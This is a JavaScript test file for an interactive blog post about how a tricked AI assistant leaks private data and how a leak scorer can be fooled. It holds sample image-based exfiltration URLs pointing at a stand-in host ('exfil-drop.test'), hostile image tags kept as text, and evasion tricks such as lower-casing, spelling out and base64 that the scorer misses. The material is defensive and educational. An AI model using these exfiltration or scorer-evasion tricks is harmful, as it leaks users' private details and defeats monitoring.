/**
 * The post "Fool the scorer": a reader writes what a tricked assistant sends, picks a guard, sees
 * what the attacker receives, the scorer's count and the reason, then calls it themselves. The
 * published page is run here around the real judging worker.
 */
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import path from "node:path";
import { describe, test } from "node:test";
import { fileURLToPath, pathToFileURL } from "node:url";
import { parse } from "node-html-parser";
import { createDetector as createJudge } from "../site/assets/js/detector-client.js";
import { startSiteWorker } from "./detector-worker.mjs";
import { readPage, siteRoot } from "./site-files.mjs";

const POST = "blog/fool-the-scorer/index.html";
const { startBench } = await import(
  pathToFileURL(path.join(siteRoot, "assets/js/scorer-bench/page/bench-view.js")).href
);
const { cases } = JSON.parse(
  readFileSync(
    path.join(path.dirname(fileURLToPath(import.meta.url)), "data/scorer-bench/cases.json"),
    "utf8",
  ),
);

const judge = createJudge({ startWorker: () => startSiteWorker("scorer-bench/worker.js") });
const { values } = await judge.load();
const squash = (text) => text.replace(/\s+/g, " ").trim();

/** Just enough of a browser around the published page for the bench's script to work in. */
async function openPost({ check = judge.check } = {}) {
  const document = readPage(POST);
  for (const element of document.querySelectorAll("*")) {
    const listeners = {};
    element.addEventListener = (type, listener) => (listeners[type] = listener);
    element.fire = (type) => listeners[type]();
    Object.defineProperty(element, "hidden", {
      get: () => element.hasAttribute("hidden"),
      set: (hidden) => (hidden ? element.setAttribute("hidden", "") : element.removeAttribute("hidden")),
    });
  }
  const bench = document.querySelector("[data-bench]");
  await startBench(bench, { check, values, debounceMs: 0 }).ready;

  const text = (selector) => bench.querySelector(selector).textContent;
  const button = (name) => {
    const found = bench
      .querySelectorAll("button")
      .filter((one) => squash(one.textContent) === name && !isHidden(one));
    assert.equal(found.length, 1, `one "${name}" button on screen`);
    return found[0];
  };
  const isHidden = (element) =>
    element !== bench && (element.hasAttribute("hidden") || isHidden(element.parentNode));
  const box = bench.querySelector("textarea");
  return {
    document,
    bench,
    box,
    text,
    press: (name) => button(name).fire("click"),
    type: (words) => {
      box.value = words;
      box.fire("input");
    },
    got: () => text("[data-got]"),
    server: () => text("[data-server]"),
    count: () => text("[data-count]"),
    why: () => bench.querySelectorAll("[data-why] li").map((item) => item.textContent),
    rows: () => bench.querySelectorAll("[data-tries] li"),
  };
}

/** The opening figure's three mails, as a reader without JavaScript sees them. */
const openingMails = readPage(POST)
  .querySelectorAll(".scorer-opening li")
  .map((item) => {
    const part = (name) => squash(item.querySelector(`[data-${name}]`).textContent);
    return { written: part("written"), sent: part("sent"), truth: part("truth"), count: part("count") };
  });

describe("the playable bench of Fool the scorer", () => {
  test("the three mails above give their three outcomes on the page", async () => {
    // The opening figure is a promise: a reader who tries those mails gets exactly that.
    const post = await openPost();
    const ideas = ["Copied as is", "Lower case", "Spelled out"];
    assert.equal(openingMails.length, ideas.length);
    for (const [index, idea] of ideas.entries()) {
      await post.press(idea);
      const mail = openingMails[index];
      assert.equal(post.box.value, mail.written, idea);
      assert.equal(post.got(), mail.sent, idea);
      assert.equal(post.count(), `The scorer counts ${mail.count.replace("Scorer: ", "")}.`, idea);
    }
    assert.deepEqual(
      openingMails.map((mail) => mail.truth),
      ["Nothing got out", "Got out, counted", "Got out, not counted"],
    );
  });

  test("the Blog card's drawing shows the same three mails and outcomes", () => {
    const drawing = parse(
      readFileSync(path.join(siteRoot, "assets/img/blog/fool-the-scorer/mails.svg"), "utf8"),
    );
    const lines = drawing.querySelectorAll("text").map((line) => squash(line.textContent));
    assert.deepEqual(
      lines,
      openingMails.flatMap((mail) => [mail.written, mail.truth, mail.count.replace("Scorer", "scorer")]),
    );
  });

  test("each guard changes what the attacker receives, and the page says why", async () => {
    // A reader sees the result of their choice and the reason for it, not only a count.
    const post = await openPost();
    await post.press("Lower case");
    assert.match(post.why()[0], /found no exact copy/);
    assert.match(post.why()[1], /Anwen Wetherby \(name\)/);
    assert.match(post.why()[1], /ACC-338181 \(account reference\)/);

    await post.press("Address check");
    assert.equal(post.got(), "Nothing: the mail was not sent.");
    assert.equal(post.count(), "The scorer counts 0 leaks.");
    assert.match(post.why()[0], /never named this address/);
    assert.match(post.why()[1], /nothing to count/);

    await post.press("No guard");
    assert.equal(post.got(), "anwen wetherby, acc-338181");
    assert.equal(post.count(), "The scorer counts 2 leaks.");
  });

  test("hiding data in an image shows what the screen shows and what the server gets", async () => {
    const post = await openPost();
    await post.press("Hide the data in an image");
    assert.equal(post.server(), "https://exfil-drop.test/pixel?d=ACC-338181");
    assert.equal(post.count(), "The scorer counts 1 leak.");

    await post.press("Image filter");
    assert.equal(post.server(), "Nothing.");
    assert.match(post.got(), /\[outside image removed\]/);
    assert.match(post.why()[0], /image filter removed 1/);

    await post.press("No guard");
    await post.press("Base64");
    assert.equal(post.count(), "The scorer counts 0 leaks.");
    assert.ok(post.why().some((reason) => reason.includes("does not prove")));

    await post.press("Plain link");
    assert.equal(post.server(), "Nothing.");
    assert.ok(post.why().some((reason) => reason.includes("until someone clicks")));
  });

  test("a reader's call adds a row and updates the agreement count", async () => {
    const post = await openPost();
    assert.ok(post.bench.querySelector("[data-history]").hidden, "nothing before the first call");

    await post.press("Spelled out");
    await post.press("Yes, it got out");
    assert.match(post.text("[data-verdict]"), /^You and the scorer disagree/);
    assert.equal(post.text("[data-agreement]"), "The scorer agrees with you on 0 of 1 try.");
    assert.equal(post.rows()[0].classNames, "apart");
    assert.match(post.rows()[0].textContent, /Value mask\. You: got out\. Scorer: 0 leaks\. You disagree\./);

    await post.press("Copied as is");
    assert.equal(post.text("[data-verdict]"), "", "the earlier verdict does not stay under a new text");
    await post.press("No, nothing did");
    assert.match(post.text("[data-verdict]"), /^You and the scorer agree that nothing got out/);
    assert.equal(post.text("[data-agreement]"), "The scorer agrees with you on 1 of 2 tries.");

    // Calling the same text through the same guard again replaces the row.
    await post.press("Yes, it got out");
    assert.equal(post.rows().length, 2);
    assert.equal(post.text("[data-agreement]"), "The scorer agrees with you on 0 of 2 tries.");
  });

  test("the way out and the guard in use are the only ones shown as picked", async () => {
    // A reader must see which guard produced the result under it.
    const post = await openPost();
    const picked = () =>
      post.bench
        .querySelectorAll("[aria-pressed='true']")
        .filter((button) => !button.parentNode.hasAttribute("hidden"))
        .map((button) => squash(button.textContent));
    assert.deepEqual(picked(), ["Mail the data out", "Value mask"]);
    await post.press("Address check");
    assert.deepEqual(picked(), ["Mail the data out", "Address check"]);
    await post.press("Hide the data in an image");
    assert.deepEqual(picked(), ["Hide the data in an image", "No guard"]);
  });

  test("each way out keeps its own text and guard", async () => {
    const post = await openPost();
    await post.press("Lower case");
    await post.press("Hide the data in an image");
    await post.press("Mail the data out");
    assert.equal(post.box.value, "anwen wetherby, acc-338181");
    assert.match(post.why()[0], /value mask/);
  });

  test("what a reader types is judged as they type", async () => {
    const post = await openPost();
    post.type("call +1 202 555 0189");
    for (let waited = 0; !post.got().includes("[PHONE_1]"); waited += 10) {
      assert.ok(waited < 5000, "the typed text was never judged");
      await new Promise((resolve) => setTimeout(resolve, 10));
    }
    assert.equal(post.got(), "call [PHONE_1]");
  });

  test("a picture address in the text stays text, so it causes no request", async () => {
    // Nothing a reader writes may load: no element is made from it, anywhere on the page.
    const post = await openPost();
    await post.press("Hide the data in an image");
    const hostile = '<img src="https://exfil-drop.test/a.png"> ![p](https://exfil-drop.test/b.png)';
    const loading = () => post.document.querySelectorAll("img, iframe, object, video, audio").length;
    const before = loading();
    post.box.value = hostile;
    post.box.fire("input");
    await post.press("Yes, it got out");
    assert.equal(loading(), before);
    assert.equal(post.rows()[0].querySelector("code").textContent, hostile);
    assert.equal(post.bench.querySelector("[data-got]").querySelectorAll("*").length, 0);
    assert.match(
      post.document.querySelector("meta[http-equiv='Content-Security-Policy']").getAttribute("content"),
      /default-src 'self'/,
    );
  });

  test("a text too slow to read gets a reason, not a stale count", async () => {
    // The worker is the boundary: it is faked to give up, as the client does after its time limit.
    let slow = false;
    const check = (text, settings) =>
      slow ? Promise.reject(Object.assign(new Error(), { reason: "timeout" })) : judge.check(text, settings);
    const post = await openPost({ check });
    slow = true;
    await post.press("Lower case");
    assert.match(post.count(), /took too long/);
    assert.equal(post.got(), "");
    await post.press("Yes, it got out");
    assert.equal(post.rows().length, 0, "nothing to call");
  });

  test("without JavaScript the figure and a note stand in for the bench", () => {
    const page = readPage(POST);
    assert.ok(page.querySelector("[data-bench]").hasAttribute("hidden"));
    assert.ok(!page.querySelector("[data-no-script]").hasAttribute("hidden"));
  });

  test("the page says what is computed live, and that no AI model is called", () => {
    const words = squash(readPage(POST).querySelector("#computed").textContent);
    assert.match(words, /run in your browser/);
    assert.match(words, /nothing on this page is recorded/);
    assert.match(words, /No AI model is called/);
    assert.ok(words.includes(`${cases.length} test texts`), "the number of cases the copy is tested on");
  });

  test("the private details shown are among those the scorer looks for", () => {
    // A detail shown as private that the scorer ignores would make its count look wrong.
    const shown = readPage(POST)
      .querySelectorAll("[data-private]")
      .map((item) => item.textContent.trim());
    assert.equal(shown.length, 3);
    for (const value of shown)
      assert.ok(
        values.some((one) => one.value === value),
        value,
      );
  });

  test("the post and Attack an AI assistant link to each other", () => {
    const links = (page) =>
      readPage(page)
        .querySelectorAll("main a")
        .map((a) => a.getAttribute("href"));
    assert.ok(links(POST).includes("../attack-an-ai-assistant/"));
    assert.ok(links("blog/attack-an-ai-assistant/index.html").includes("../fool-the-scorer/"));
  });
});
